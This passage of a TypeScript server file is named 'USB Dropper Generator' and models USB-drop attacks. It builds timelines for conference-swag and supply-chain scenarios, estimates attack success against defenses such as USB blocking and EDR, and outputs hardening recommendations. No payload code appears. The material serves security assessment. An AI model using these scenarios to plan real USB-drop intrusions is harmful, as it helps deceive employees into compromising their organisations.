        { time: '+2h:05s', event: 'Recipient inserts USB to view contents', detected: hasUSBBlocking ? true : false },
        { time: '+2h:06s', event: 'Attack executes', detected: hasEDR ? true : false }
      );
      break;

    case 'conference':
      timeline.push(
        { time: '0:00', event: 'Attacker distributes "branded" USBs at conference booth', detected: false },
        { time: '+1 hour', event: 'Attendee receives USB, assumes it\'s conference swag', detected: hasUserTraining ? true : false },
        { time: '+4 hours', event: 'Attendee plugs into laptop to copy presentation files', detected: hasUSBBlocking ? true : false },
        { time: '+4h:01s', event: 'Attack launches in background', detected: hasEDR ? true : false }
      );
      break;

    case 'supply_chain':
      timeline.push(
        { time: '-2 weeks', event: 'Attacker compromises supplier or intercepts shipment', detected: false },
        { time: '-1 week', event: 'Compromised USB device inserted into product packaging', detected: false },
        { time: '0:00', event: 'Organization receives and deploys equipment', detected: false },
        { time: '+1 day', event: 'Employee uses equipment, USB connects to internal network', detected: hasEDR ? true : false },
        { time: '+1 day:01s', event: 'Implant establishes persistent access', detected: hasApplicationWhitelisting ? true : false }
      );
      break;
  }

  // Adjust probability based on controls
  if (hasUSBBlocking) successProbability -= 60;
  if (hasEDR) successProbability -= 20;
  if (hasApplicationWhitelisting) successProbability -= 25;
  if (hasUserTraining) successProbability -= 15;

  successProbability = Math.max(5, Math.min(95, successProbability));

  return {
    scenario,
    successProbability,
    timeline,
    recommendations: [
      ...(!hasUSBBlocking ? ['Implement USB device allowlisting/blocking'] : []),
      ...(!hasEDR ? ['Deploy endpoint detection and response solution'] : []),
      ...(!hasApplicationWhitelisting ? ['Consider application control policies'] : []),
      ...(!hasUserTraining ? ['Conduct security awareness training about USB risks'] : []),
      'Implement principle of least privilege',
      'Consider physical USB ports locks for sensitive workstations',
      'Monitor for unauthorized USB device connections'
    ].filter(Boolean) as string[]
  };
}

// ============================================================================
// SERVER STARTUP
// ============================================================================

logger.info(`Starting USB Dropper Generator on port ${PORT}`);

const server = serve({
  port: PORT,
  fetch: handleRequest
});

logger.info(`USB Dropper Generator started successfully on http://localhost:${PORT}`);
console.log(`💾 USB Security Tool running on http://localhost:${PORT}`);
